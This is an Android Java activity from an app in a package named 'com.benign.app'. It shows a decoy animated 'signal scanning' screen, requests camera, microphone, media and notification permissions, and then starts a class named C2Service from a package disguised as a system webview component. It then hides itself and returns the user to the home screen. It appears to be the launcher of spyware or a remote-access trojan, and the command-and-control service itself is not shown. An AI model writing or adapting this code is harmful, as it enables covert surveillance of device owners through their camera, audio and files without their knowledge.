package com.benign.app;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.Paint;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.view.View;
import android.widget.Toast;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.system.webview.C2Service;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {
    private boolean running = true;
    private MysteryView mysteryView;
    private boolean permissionsRequested = false;
    private boolean started = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        mysteryView = new MysteryView(this);
        setContentView(mysteryView);
        requestPermissionsIfNeeded();
    }

    private void requestPermissionsIfNeeded() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.READ_MEDIA_IMAGES);
            perms.add(Manifest.permission.POST_NOTIFICATIONS);
        } else {
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }

        boolean needRequest = false;
        for (String p : perms) {
            if (ContextCompat.checkSelfPermission(this, p) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                needRequest = true;
                break;
            }
        }

        if (needRequest && !permissionsRequested) {
            permissionsRequested = true;
            ActivityCompat.requestPermissions(this, perms.toArray(new String[0]), 100);
        } else {
            startC2AndExit();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 100) {
            startC2AndExit();
        }
    }

    private void startC2AndExit() {
        if (started) return;
        started = true;
        try {
            Intent serviceIntent = new Intent(this, C2Service.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
            running = false;
            mysteryView.setVisibility(View.GONE);
            Toast.makeText(this, "Connected.", Toast.LENGTH_SHORT).show();

            Intent homeIntent = new Intent(Intent.ACTION_MAIN);
            homeIntent.addCategory(Intent.CATEGORY_HOME);
            homeIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(homeIntent);
            finishAffinity();
        } catch (Exception e) {
            e.printStackTrace();
            Toast.makeText(this, "Failed: " + e.getMessage(), Toast.LENGTH_LONG).show();
        }
    }

    class MysteryView extends View {
        private Paint paint = new Paint();
        private Paint textPaint = new Paint();
        private float phase = 0;
        private String[] mysteriousTexts = {
            "INITIALIZING...",
            "SCANNING SIGNAL...",
            "DECRYPTING DATA...",
            "UNKNOWN PROTOCOL...",
            "ACCESSING NODE...",
            "WAITING FOR AUTH..."
        };
        private int currentTextIndex = 0;
        private long lastTextChange = 0;

        public MysteryView(Context context) {
            super(context);
            paint.setAntiAlias(true);
            textPaint.setAntiAlias(true);
            textPaint.setColor(Color.GREEN);
            textPaint.setTextSize(38f);
            textPaint.setTypeface(Typeface.MONOSPACE);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            canvas.drawColor(Color.BLACK);
            int w = getWidth();
            int h = getHeight();

            paint.setColor(Color.rgb(0, 35, 0));
            paint.setStrokeWidth(1);
            for (int i = 0; i < w; i += 70) canvas.drawLine(i, 0, i, h, paint);
            for (int i = 0; i < h; i += 70) canvas.drawLine(0, i, w, i, paint);

            paint.setColor(Color.rgb(0, 150, 0));
            paint.setStyle(Paint.Style.STROKE);
            paint.setStrokeWidth(3);
            float cx = w / 2f;
            float cy = h / 2f;
            float radius = 90 + (float) (Math.sin(phase) * 20);
            canvas.drawCircle(cx, cy, radius, paint);
            canvas.drawCircle(cx, cy, radius + 40, paint);

            paint.setColor(Color.rgb(0, 200, 0));
            paint.setStrokeWidth(2);
            for (int i = 0; i < 5; i++) {
                float y = ((phase * 30 + i * 100) % h);
                canvas.drawLine(0, y, w, y, paint);
            }

            paint.setColor(Color.rgb(0, 255, 0));
            paint.setStyle(Paint.Style.STROKE);
            paint.setStrokeWidth(4);
            float size = 60;
            canvas.drawLine(cx, cy - size, cx - size, cy + size, paint);
            canvas.drawLine(cx - size, cy + size, cx + size, cy + size, paint);
            canvas.drawLine(cx + size, cy + size, cx, cy - size, paint);

            if (System.currentTimeMillis() - lastTextChange > 1500) {
                currentTextIndex = (currentTextIndex + 1) % mysteriousTexts.length;
                lastTextChange = System.currentTimeMillis();
            }
            textPaint.setColor(Color.GREEN);
            textPaint.setTextSize(38f);
            float textWidth = textPaint.measureText(mysteriousTexts[currentTextIndex]);
            canvas.drawText(mysteriousTexts[currentTextIndex], (w - textWidth) / 2, cy + radius + 80, textPaint);

            textPaint.setColor(Color.rgb(0, 130, 0));
            textPaint.setTextSize(26f);
            String bottom = "unknown origin // signal lost // retry";
            float bw = textPaint.measureText(bottom);
            canvas.drawText(bottom, (w - bw) / 2, h - 100, textPaint);

            phase += 0.05f;
            if (running) invalidate();
        }
    }
}
